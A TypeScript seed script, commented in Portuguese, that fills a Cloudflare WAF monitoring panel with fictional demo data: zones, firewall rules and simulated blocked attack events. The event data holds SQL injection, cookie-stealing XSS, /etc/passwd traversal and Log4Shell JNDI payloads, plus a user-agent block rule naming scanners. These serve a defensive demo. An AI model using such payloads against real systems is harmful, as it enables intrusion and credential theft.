// Gera dados FICTÍCIOS para o ambiente de desenvolvimento (wrangler dev --local): capturas de tela, demonstrações e testes.
// Domínios .example/exemplo, IPs das faixas de documentação (RFC 5737) e ASNs privados/de documentação: nada aqui é real.
//
//   npx esbuild scripts/seed-demo.ts --bundle --platform=node --format=esm --outfile=/tmp/seed-demo.mjs
//   node /tmp/seed-demo.mjs > /tmp/seed-demo.sql
//   npx wrangler d1 execute cf-waf-panel --local --file=/tmp/seed-demo.sql
//
// Reexecutar não duplica: o script apaga as zonas de demonstração (ids "de0…") antes de recriá-las.

import { classify } from "../src/hunting";

let s = 20261130;
const rnd = () => { s = (s * 1664525 + 1013904223) >>> 0; return s / 2 ** 32; };
const pick = <T,>(a: T[]): T => a[Math.floor(rnd() * a.length)];
const int = (a: number, b: number) => a + Math.floor(rnd() * (b - a + 1));
const hex = (n: number) => Array.from({ length: n }, () => int(0, 15).toString(16)).join("");
const q = (v: unknown) => v === null || v === undefined ? "NULL" : typeof v === "number" ? String(v) : `'${String(v).replace(/'/g, "''")}'`;
const now = Date.now();
const iso = (ms: number) => new Date(ms).toISOString().replace(/\.\d{3}Z$/, "Z");
const out: string[] = [];
const sql = (x: string) => out.push(x + ";");

const ZONES = [
  { id: "de0" + "1".repeat(29), name: "exemplo.com.br", plan: "Business", hosts: ["www.exemplo.com.br", "app.exemplo.com.br", "api.exemplo.com.br", "intranet.exemplo.com.br"], weight: 5 },
  { id: "de0" + "2".repeat(29), name: "loja-exemplo.com.br", plan: "Pro", hosts: ["www.loja-exemplo.com.br", "checkout.loja-exemplo.com.br"], weight: 3 },
  { id: "de0" + "3".repeat(29), name: "docs-exemplo.dev", plan: "Free", hosts: ["docs-exemplo.dev", "status.docs-exemplo.dev"], weight: 1 },
];

// Atacantes fictícios (faixas de documentação). ASNs 64496–64511 e 65536+ são reservados para documentação/uso privado.
const ATK = [
  { ip: "203.0.113.45", asn: "64496", desc: "HOSTING-EXEMPLO-A", cc: "RU", ua: "sqlmap/1.7.2#stable (https://sqlmap.org)", kind: "sqli" },
  { ip: "203.0.113.46", asn: "64496", desc: "HOSTING-EXEMPLO-A", cc: "RU", ua: "sqlmap/1.7.2#stable (https://sqlmap.org)", kind: "sqli" },
  { ip: "198.51.100.23", asn: "64497", desc: "VPS-EXEMPLO-B", cc: "CN", ua: "Mozilla/5.0 (compatible; Nmap Scripting Engine)", kind: "scan" },
  { ip: "198.51.100.77", asn: "64497", desc: "VPS-EXEMPLO-B", cc: "CN", ua: "masscan/1.3", kind: "scan" },
  { ip: "192.0.2.14", asn: "64498", desc: "CLOUD-EXEMPLO-C", cc: "US", ua: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36", kind: "wp" },
  { ip: "192.0.2.15", asn: "64498", desc: "CLOUD-EXEMPLO-C", cc: "US", ua: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36", kind: "wp" },
  { ip: "192.0.2.16", asn: "64498", desc: "CLOUD-EXEMPLO-C", cc: "US", ua: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36", kind: "wp" },
  { ip: "203.0.113.200", asn: "64499", desc: "TELECOM-EXEMPLO-D", cc: "BR", ua: "python-requests/2.31.0", kind: "cred" },
  { ip: "203.0.113.201", asn: "64499", desc: "TELECOM-EXEMPLO-D", cc: "BR", ua: "python-requests/2.31.0", kind: "cred" },
  { ip: "198.51.100.150", asn: "64500", desc: "DATACENTER-EXEMPLO-E", cc: "NL", ua: "Mozilla/5.0 (compatible; Nuclei - Open-source project)", kind: "probe" },
  { ip: "192.0.2.99", asn: "64501", desc: "ISP-EXEMPLO-F", cc: "DE", ua: "Mozilla/5.0 zgrab/0.x", kind: "probe" },
  { ip: "198.51.100.222", asn: "64502", desc: "HOSTING-EXEMPLO-G", cc: "KR", ua: "${jndi:ldap://203.0.113.9/a}", kind: "log4j" },
  { ip: "203.0.113.88", asn: "64503", desc: "ISP-EXEMPLO-H", cc: "IN", ua: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/119.0", kind: "xss" },
  { ip: "192.0.2.180", asn: "64504", desc: "CLOUD-EXEMPLO-I", cc: "FR", ua: "curl/8.4.0", kind: "lfi" },
  { ip: "198.51.100.31", asn: "64505", desc: "ISP-EXEMPLO-J", cc: "VN", ua: "Go-http-client/1.1", kind: "bot" },
  { ip: "203.0.113.120", asn: "64506", desc: "ISP-EXEMPLO-K", cc: "ID", ua: "Mozilla/5.0 (Linux; Android 10) Chrome/110.0 Mobile", kind: "bot" },
];
const NOISE_CC = ["BR", "BR", "BR", "BR", "US", "PT", "AR", "MX", "DE", "GB", "JP", "CA", "FR", "IT", "ES", "CL", "CO"];
const BR_UA = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/119.0 Safari/537.36", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 Mobile Safari", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15", "Mozilla/5.0 (Linux; Android 13) Chrome/119.0 Mobile Safari/537.36"];

const RULES = {
  sqli: [{ id: hex(32), src: "firewallManaged", desc: "SQLi - Libs", act: "block" }, { id: hex(32), src: "waf", desc: "SQLi - Comment", act: "block" }, { id: hex(32), src: "firewallManaged", desc: "SQLi - Libs (somente registro)", act: "log" }],
  xss: [{ id: hex(32), src: "firewallManaged", desc: "XSS - Script Tag", act: "block" }],
  lfi: [{ id: hex(32), src: "firewallManaged", desc: "Directory Traversal", act: "block" }, { id: hex(32), src: "firewallManaged", desc: "Directory Traversal (somente registro)", act: "log" }],
  log4j: [{ id: hex(32), src: "firewallManaged", desc: "Log4J Exploit Attempt", act: "block" }],
  wp: [{ id: hex(32), src: "firewallCustom", desc: "Bloquear wp-login/xmlrpc fora do Brasil", act: "managed_challenge" }, { id: hex(32), src: "rateLimit", desc: "Limite de tentativas em /wp-login.php", act: "block" }],
  cred: [{ id: hex(32), src: "rateLimit", desc: "Limite de tentativas de login", act: "block" }, { id: hex(32), src: "botFight", desc: "Bot Fight Mode", act: "managed_challenge" }],
  scan: [{ id: hex(32), src: "firewallCustom", desc: "Bloquear scanners conhecidos", act: "block" }, { id: hex(32), src: "l7ddos", desc: "HTTP DDoS Protection", act: "block" }],
  probe: [{ id: hex(32), src: "firewallCustom", desc: "Bloquear arquivos sensíveis (.env, .git)", act: "block" }, { id: hex(32), src: "firewallManaged", desc: "Sensitive Files", act: "log" }],
  bot: [{ id: hex(32), src: "botFight", desc: "Bot Fight Mode", act: "managed_challenge" }],
  noise: [{ id: hex(32), src: "firewallCustom", desc: "Desafio para países fora da lista", act: "managed_challenge" }],
} as Record<string, { id: string; src: string; desc: string; act: string }[]>;

function pathFor(kind: string): { path: string; query: string | null; method: string; edge: number; origin: number | null; scores: [number, number, number, number] } {
  const b = (path: string, query: string | null, edge = 403, origin: number | null = null, scores: [number, number, number, number] = [0, 0, 0, 0], method = "GET") => ({ path, query, method, edge, origin, scores });
  switch (kind) {
    case "sqli": return pick([
      b("/produtos", "?id=1%27%20OR%20%271%27%3D%271", 403, null, [4, 2, 90, 80]),
      b("/busca", "?q=1%20UNION%20SELECT%20username,password%20FROM%20users--", 403, null, [2, 1, 95, 90]),
      b("/api/v1/clientes", "?id=1;DROP%20TABLE%20users", 403, null, [3, 1, 92, 85]),
      b("/relatorio", "?ordem=id%20AND%20SLEEP(5)", 200, 200, [20, 8, 70, 60]),
    ]);
    case "scan": return pick([b("/", null, 403), b("/admin", null, 403), b("/phpmyadmin/", null, 404, 404), b("/server-status", null, 403), b("/actuator/health", null, 403), b("/.git/config", null, 403)]);
    case "wp": return pick([b("/wp-login.php", null, 403, null, [30, 20, 20, 20], "POST"), b("/xmlrpc.php", null, 403, null, [25, 15, 15, 15], "POST"), b("/wp-admin/admin-ajax.php", null, 403), b("/wp-content/plugins/revslider/temp/update_extract/", null, 403)]);
    case "cred": return pick([b("/api/login", null, 429, null, [40, 30, 30, 30], "POST"), b("/login", null, 403, null, [35, 25, 25, 25], "POST"), b("/api/v1/auth/token", null, 401, 401, [30, 20, 20, 20], "POST")]);
    case "probe": return pick([b("/.env", null, 403), b("/.aws/credentials", null, 403), b("/config.json", null, 200, 200, [50, 40, 40, 40]), b("/backup.zip", null, 404, 404), b("/.git/HEAD", null, 403), b("/composer.json", null, 200, 200)]);
    case "log4j": return b("/", "?x=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D", 403, null, [2, 2, 2, 2]);
    case "xss": return pick([b("/busca", "?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", 403, null, [5, 80, 2, 2]), b("/comentarios", "?texto=%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E", 403, null, [4, 85, 3, 3])]);
    case "lfi": return pick([b("/download", "?arquivo=..%2F..%2F..%2Fetc%2Fpasswd", 403, null, [6, 5, 4, 3]), b("/static/..%2f..%2f..%2fetc%2fshadow", null, 403)]);
    case "bot": return pick([b("/api/v1/produtos", "?pagina=" + int(1, 400), 200, 200), b("/catalogo", null, 403), b("/sitemap.xml", null, 200, 200)]);
    default: return pick([b("/", null, 200, 200), b("/produtos", null, 200, 200), b("/contato", null, 200, 200), b("/api/v1/status", null, 200, 200)]);
  }
}

// ---------------------------------------------------------------- limpa o que for de demonstração
const ids = ZONES.map((z) => q(z.id)).join(",");
for (const t of ["probe_results", "ct_names", "ct_state", "exposure_scan", "security_events", "zone_settings", "dns_records", "rulesets", "rules", "ip_access_rules", "sync_state", "ingest_daily", "incidents", "config_changes", "report_files"]) {
  sql(`DELETE FROM ${t} WHERE zone_id IN (${ids})`);
}
sql(`DELETE FROM zones WHERE id IN (${ids})`);
sql("DELETE FROM trusted WHERE created_by = 'demo@exemplo.com.br'");

// ---------------------------------------------------------------- zonas, configuração
const ts = iso(now - 120_000);
const days = 7;
for (const z of ZONES) {
  sql(`INSERT INTO zones (id, name, status, plan, paused, account, synced_at) VALUES (${q(z.id)}, ${q(z.name)}, 'active', ${q(z.plan)}, 0, 'Conta Exemplo', ${q(ts)})`);
  const good = z.plan !== "Free";
  const settings: Record<string, unknown> = {
    ssl: good ? "strict" : "full", always_use_https: "on", min_tls_version: good ? "1.2" : "1.0", tls_1_3: "on",
    security_level: good ? "high" : "low", browser_check: good ? "on" : "off", automatic_https_rewrites: "on", tls_client_auth: good ? "on" : "off",
    security_header: { strict_transport_security: { enabled: good, max_age: good ? 31536000 : 0, include_subdomains: good, preload: false, nosniff: true } },
    waf: good ? "on" : "off", challenge_ttl: 1800, opportunistic_encryption: "on", http3: "on", ipv6: "on", websockets: "on", brotli: "on",
  };
  for (const [k, v] of Object.entries(settings)) sql(`INSERT INTO zone_settings (zone_id, setting_id, value, synced_at) VALUES (${q(z.id)}, ${q(k)}, ${q(JSON.stringify(v))}, ${q(ts)})`);
  const dns: [string, string, string, number][] = [
    ["A", z.name, "198.51.100.10", 1], ["CNAME", "www." + z.name, z.name, 1], ["A", "origem." + z.name, "198.51.100.10", 0],
    ["MX", z.name, "10 mx1." + z.name, 0], ["TXT", z.name, "v=spf1 include:_spf.exemplo.net ~all", 0], ["TXT", "_dmarc." + z.name, "v=DMARC1; p=none; rua=mailto:dmarc@" + z.name, 0],
    ["CNAME", "legado." + z.name, "app-descontinuado.exemplo.net", 1], ["A", "api." + z.name, "198.51.100.11", 1], ["AAAA", z.name, "2001:db8::10", 1],
  ];
  dns.forEach(([type, name, content, proxied], i) => sql(`INSERT INTO dns_records (id, zone_id, type, name, content, proxied, ttl, comment, modified_on, synced_at) VALUES (${q(z.id.slice(0, 30) + String(i).padStart(2, "0"))}, ${q(z.id)}, ${q(type)}, ${q(name)}, ${q(content)}, ${proxied}, 1, NULL, ${q(iso(now - 86400_000 * 20))}, ${q(ts)})`));
  const rs = (id: string, name: string, phase: string) => sql(`INSERT INTO rulesets (id, zone_id, name, phase, kind, description, version, last_updated, synced_at) VALUES (${q(id)}, ${q(z.id)}, ${q(name)}, ${q(phase)}, 'zone', '', '3', ${q(iso(now - 86400_000 * 5))}, ${q(ts)})`);
  rs("cu" + z.id.slice(2, 31), "Regras personalizadas", "http_request_firewall_custom");
  rs("ma" + z.id.slice(2, 31), "Regras gerenciadas", "http_request_firewall_managed");
  rs("rl" + z.id.slice(2, 31), "Limitação de taxa", "http_ratelimit");
  const rule = (rsid: string, phase: string, pos: number, action: string, expr: string, desc: string, params: unknown = null, rl: unknown = null) =>
    sql(`INSERT INTO rules (id, ruleset_id, zone_id, phase, position, action, expression, description, enabled, ref, action_parameters, ratelimit, last_updated, synced_at) VALUES (${q(hex(32))}, ${q(rsid)}, ${q(z.id)}, ${q(phase)}, ${pos}, ${q(action)}, ${q(expr)}, ${q(desc)}, 1, NULL, ${q(params && JSON.stringify(params))}, ${q(rl && JSON.stringify(rl))}, ${q(iso(now - 86400_000 * 5))}, ${q(ts)})`);
  const c = "cu" + z.id.slice(2, 31), m = "ma" + z.id.slice(2, 31), r = "rl" + z.id.slice(2, 31);
  rule(c, "http_request_firewall_custom", 1, "block", '(http.request.uri.path contains "/.env") or (http.request.uri.path contains "/.git")', "Bloquear arquivos sensíveis (.env, .git)");
  rule(c, "http_request_firewall_custom", 2, "managed_challenge", '(http.request.uri.path contains "/wp-login.php" and ip.geoip.country ne "BR")', "Bloquear wp-login/xmlrpc fora do Brasil");
  rule(c, "http_request_firewall_custom", 3, "block", '(http.user_agent contains "sqlmap") or (http.user_agent contains "nikto") or (http.user_agent contains "masscan")', "Bloquear scanners conhecidos");
  rule(c, "http_request_firewall_custom", 4, "skip", '(ip.src in {203.0.113.250})', "Liberar scanner interno de vulnerabilidades", { ruleset: "current" });
  if (good) rule(m, "http_request_firewall_managed", 1, "execute", "true", "Cloudflare Managed Ruleset", { id: "efb7b8c949ac4650a09736fc376e9aee" });
  if (good) rule(m, "http_request_firewall_managed", 2, "execute", "true", "Cloudflare OWASP Core Ruleset", { id: "4814384a9e5d4991b9815dcfc25d2f1f" });
  rule(r, "http_ratelimit", 1, "block", '(http.request.uri.path eq "/api/login")', "Limite de tentativas de login", null, { characteristics: ["ip.src"], period: 60, requests_per_period: 20, mitigation_timeout: 600 });
  for (const [mode, target, value, notes] of [["block", "ip", "203.0.113.45", "sqlmap — bloqueado manualmente"], ["challenge", "country", "KP", "Sem clientes nesse país"], ["whitelist", "ip", "203.0.113.250", "Scanner interno de vulnerabilidades"]]) {
    sql(`INSERT INTO ip_access_rules (id, zone_id, mode, target, value, notes, scope, modified_on, synced_at) VALUES (${q(hex(32))}, ${q(z.id)}, ${q(mode)}, ${q(target)}, ${q(value)}, ${q(notes)}, 'zone', ${q(iso(now - 86400_000 * 3))}, ${q(ts)})`);
  }
  sql(`INSERT OR REPLACE INTO sync_state (zone_id, kind, last_ts, last_run, last_error) VALUES (${q(z.id)}, 'events', ${q(ts)}, ${q(ts)}, NULL)`);
  sql(`INSERT OR REPLACE INTO sync_state (zone_id, kind, last_ts, last_run, last_error) VALUES (${q(z.id)}, 'config', NULL, ${q(ts)}, NULL)`);
}

// ---------------------------------------------------------------- eventos
const COLS = "zone_id, datetime, ray_name, action, source, rule_id, ruleset_id, description, kind, match_index, client_ip, client_asn, client_asn_desc, country, host, method, path, query, user_agent, edge_status, origin_status, sample_interval, hunt_flags, mitre, hunt_match, attack_score, sqli_score, xss_score, rce_score, bot_score, ja4, ip_class, leaked_cred";
const perDay = new Map<string, number>();
const seenKey = new Set<string>();
let total = 0;
function ev(z: (typeof ZONES)[number], t: number, a: { ip: string; asn: string; desc: string; cc: string; ua: string } , kind: string) {
  const p = pathFor(kind);
  const rl = pick(RULES[kind] ?? RULES.noise);
  const ray = hex(16) + "-GRU";
  const dt = iso(t);
  const key = `${z.id}|${dt}|${ray}|${rl.id}`;
  if (seenKey.has(key)) return;
  seenKey.add(key);
  const sig = { source: rl.src, attack: p.scores[0] || null, sqli: p.scores[2] || null, xss: p.scores[1] || null, rce: p.scores[3] || null, bot: kind === "bot" || kind === "cred" ? int(1, 20) : null, leaked: kind === "cred" && rnd() < 0.2 ? "password_leaked" : null, ipClass: kind === "bot" ? "badHost" : "unknown", country: a.cc };
  const c = classify(p.path, p.query, a.ua, sig as any);
  const host = pick(z.hosts);
  sql(`INSERT OR IGNORE INTO security_events (${COLS}) VALUES (${[
    q(z.id), q(dt), q(ray), q(rl.act), q(rl.src), q(rl.id), "NULL", q(rl.desc), "NULL", 0, q(a.ip), q(a.asn), q(a.desc), q(a.cc), q(host), q(p.method), q(p.path), q(p.query), q(a.ua),
    p.edge, p.origin ?? "NULL", 1, q(c.flags), q(c.techniques.join(",") || null), q(c.matches.join(",") || null),
    q(p.scores[0] || null), q(p.scores[2] || null), q(p.scores[1] || null), q(p.scores[3] || null), q(sig.bot), q(kind === "bot" ? "t13d1516h2_8daaf6152771_b186095e22b6" : null), q(sig.ipClass), q(sig.leaked),
  ].join(", ")})`);
  perDay.set(`${z.id}|${dt.slice(0, 10)}`, (perDay.get(`${z.id}|${dt.slice(0, 10)}`) || 0) + 1);
  total++;
}
const tick = 1000;
// campanhas: cada atacante age em 1–3 rajadas de 5–40 min em hosts de uma zona
for (const a of ATK) {
  const bursts = int(1, 3);
  for (let b = 0; b < bursts; b++) {
    const z = pick(ZONES.flatMap((x) => Array(x.weight).fill(x)));
    // a primeira rajada cai nas últimas 22 h (a correlação inicial olha 24 h); as outras, nos 7 dias
    const start = now - (b === 0 ? int(20, 22 * 60) : int(20, days * 1440 - 60)) * 60_000;
    const n = int(30, 220);
    const span = int(5, 40) * 60_000;
    for (let i = 0; i < n; i++) ev(z, start + Math.floor((i / n) * span) + int(0, 20) * tick, a, a.kind);
  }
}
// ruído normal: requisições comuns desafiadas/registradas, espalhadas nos 7 dias
for (let i = 0; i < 900; i++) {
  const z = pick(ZONES.flatMap((x) => Array(x.weight).fill(x)));
  const cc = pick(NOISE_CC);
  ev(z, now - int(1, days * 1440) * 60_000 - int(0, 59) * tick, { ip: `198.18.${int(0, 255)}.${int(1, 254)}`, asn: String(64510 + int(0, 12)), desc: "ISP-EXEMPLO-" + pick(["L", "M", "N", "O"]), cc, ua: pick(BR_UA) }, "noise");
}
for (const [k, n] of perDay) { const [zid, day] = k.split("|"); sql(`INSERT OR REPLACE INTO ingest_daily (zone_id, day, events) VALUES (${q(zid)}, ${q(day)}, ${n})`); }

// ---------------------------------------------------------------- inventário confiável (whitelist)
for (const [type, value, category, name, owner] of [
  ["ip", "203.0.113.250", "Scanner interno", "Scanner de vulnerabilidades", "Segurança da Informação"],
  ["cidr", "198.51.100.0/28", "Escritório", "Escritório São Paulo", "Infraestrutura"],
  ["ip", "192.0.2.50", "Monitoramento", "Monitor de disponibilidade", "NOC"],
]) sql(`INSERT OR IGNORE INTO trusted (type, value, category, name, owner, mode, expires_at, created_at, created_by) VALUES (${q(type)}, ${q(value)}, ${q(category)}, ${q(name)}, ${q(owner)}, 'skip', NULL, ${q(iso(now))}, 'demo@exemplo.com.br')`);


// ---------------------------------------------------------------- exposição (CT), mudanças de configuração e testes de borda
for (const z of ZONES) {
  for (const [name, days, hasDns] of [["homologacao." + z.name, 9, 0], ["teste-api." + z.name, 21, 0], ["www." + z.name, 120, 1], ["api." + z.name, 120, 1], ["vpn." + z.name, 14, 0]] as [string, number, number][]) {
    sql(`INSERT OR REPLACE INTO ct_names (zone_id, name, first_seen, issuer, not_before, has_dns) VALUES (${q(z.id)}, ${q(name)}, ${q(iso(now - days * 86400_000))}, 'Let''s Encrypt R11', ${q(iso(now - days * 86400_000))}, ${hasDns})`);
  }
  sql(`INSERT OR REPLACE INTO ct_state (zone_id, last_run, complete, error) VALUES (${q(z.id)}, ${q(ts)}, 1, NULL)`);
  const ch: [string, string, string, string, string | null, string | null, string][] = [
    ["dns", "added", "A origem." + z.name, "", null, "198.51.100.10 (DNS only)", "externo"],
    ["settings", "changed", "min_tls_version", "", "1.2", "1.0", "externo"],
    ["rules", "added", "Bloquear scanners conhecidos", "", null, "block", "painel"],
    ["rules", "changed", "Limite de tentativas de login", "", "10 req/min", "20 req/min", "painel"],
    ["dns", "removed", "CNAME antigo." + z.name, "", "app-antigo.exemplo.net", null, "externo"],
  ];
  ch.forEach(([section, kind, item, _x, before, after, via], i) => sql(`INSERT INTO config_changes (at, zone_id, section, kind, item, before, after, via) VALUES (${q(iso(now - (i + 1) * 9 * 3600_000))}, ${q(z.id)}, ${q(section)}, ${q(kind)}, ${q(item)}, ${q(before)}, ${q(after)}, ${q(via)})`));
}
for (const [probe, verdict, status] of [["SQLi simples", "bloqueado", 403], ["XSS refletido", "bloqueado", 403], ["Traversal", "bloqueado", 403], ["Scanner (sqlmap)", "bloqueado", 403], ["Arquivo .env", "bloqueado", 403], ["Log4Shell", "desafio", 403]] as [string, string, number][]) {
  sql(`INSERT INTO probe_results (at, zone_id, host, probe, status, verdict, run_by) VALUES (${q(iso(now - 3 * 3600_000))}, ${q(ZONES[0].id)}, 'www.exemplo.com.br', ${q(probe)}, ${status}, ${q(verdict)}, 'ana.silva@exemplo.com.br')`);
}

console.log(out.join("\n"));
console.error(`eventos: ${total}`);
